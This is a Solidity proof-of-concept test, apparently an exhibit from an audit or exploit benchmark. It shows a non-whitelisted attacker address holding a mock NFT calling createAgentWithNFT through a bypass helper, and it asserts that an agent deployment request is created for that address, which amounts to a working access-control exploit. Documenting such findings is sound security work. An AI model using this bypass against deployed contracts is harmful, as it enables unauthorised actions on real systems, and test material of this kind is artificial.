// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_576_L10_r1 is ExhibitHarness {
    address constant ATTACKER = address(0xBEEF);
    bytes32 constant PROJECT_ID = bytes32(uint256(0x1234));

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        MockERC721 nft = new MockERC721();
        nft.mint(ATTACKER, 1);
        blueprint.setNFTContractAddress(address(nft));

        assertFalse(blueprint.isWhitelistUser(ATTACKER), "attacker should not be whitelisted");

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            PROJECT_ID,
            "base64Proposal",
            address(0),
            "https://example.com",
            uint256(1)
        );

        vm.prank(ATTACKER);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertTrue(
            blueprint.getLatestDeploymentRequestID(ATTACKER) != bytes32(0),
            "agent not created for non-whitelisted attacker"
        );
    }
}
